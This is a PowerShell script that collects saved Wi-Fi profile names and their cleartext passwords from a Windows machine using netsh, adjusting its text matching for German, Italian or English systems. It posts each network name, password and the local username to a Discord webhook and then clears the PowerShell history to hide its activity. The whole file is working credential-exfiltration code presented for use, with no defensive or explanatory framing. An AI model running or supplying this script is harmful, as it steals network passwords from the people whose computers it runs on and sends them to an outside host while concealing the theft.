# Determine system language
$language = (Get-Culture).TwoLetterISOLanguageName

# Setup language-specific matching criteria
switch ($language) {
    'de' { 
        $profileRegex = 'Profil für alle Benutzer\s*:\s*(.+)'
        $keyRegex     = 'Schlüsselinhalt\s*:\s*(.+)'
    }
    'it' { 
        $profileRegex = 'Tutti i profili utente\s*:\s*(.+)'
        $keyRegex     = 'Contenuto chiave\s*:\s*(.+)'
    }
    default { 
        $profileRegex = 'All User Profile\s*:\s*(.+)'
        $keyRegex     = 'Key Content\s*:\s*(.+)'
    }
}

# Ensure the webhook URL variable is set correctly before running
# $discord = 'https://ptb.discord.com/api/webhooks/...'

# Retrieve profiles using native string extraction
$profiles = netsh wlan show profiles | ForEach-Object {
    if ($_ -match $profileRegex) {
        $Matches[1].Trim()
    }
}

foreach ($wlan in $profiles) {
    # Skip empty lines
    if ([string]::IsNullOrWhiteSpace($wlan)) { continue }

    # Retrieve specific profile details
    $profileDetails = netsh wlan show profile name="$wlan" key=clear
    
    $passw = ""
    foreach ($line in $profileDetails) {
        if ($line -match $keyRegex) {
            $passw = $Matches[1].Trim()
            break
        }
    }

    # Construct the payload
    $Body = @{
        'username' = "$($env:username) | $wlan"
        'content'  = if ($passw) { $passw } else { "[No Key Found or Open Network]" }
    }

    # Send data to the Discord webhook
    try {
        Invoke-RestMethod -ContentType 'application/json' -Uri $discord -Method Post -Body ($Body | ConvertTo-Json)
    } catch {
        Write-Error "Failed to send payload: $_"
    }
}

# Clear history safely
Clear-History
